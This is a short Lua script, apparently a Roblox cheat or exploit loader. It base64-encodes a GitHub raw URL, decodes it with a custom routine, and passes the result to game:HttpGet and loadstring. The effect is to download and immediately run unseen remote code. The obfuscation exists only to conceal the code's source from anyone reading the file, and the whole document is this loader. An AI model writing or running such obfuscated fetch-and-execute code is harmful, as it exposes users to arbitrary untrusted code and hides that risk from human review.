local b='aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL2RlbGtoYXl6ZXIvRkgvcmVmcy9oZWFkcy9tYWluL0ZILmx1YQ=='

local function d(s)
    local t={}
    local c='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
    s=s:gsub('[^'..c..'=]','')
    return (s:gsub('.',function(x)
        if x=='=' then return '' end
        local r,f='',(c:find(x)-1)
        for i=6,1,-1 do
            r=r..(f%2^i-f%2^(i-1)>0 and '1' or '0')
        end
        return r
    end):gsub('%d%d%d?%d?%d?%d?%d?%d?',function(x)
        if #x~=8 then return '' end
        local n=0
        for i=1,8 do
            n=n+(x:sub(i,i)=='1' and 2^(8-i) or 0)
        end
        return string.char(n)
    end))
end

loadstring(game:HttpGet(d(b)))()
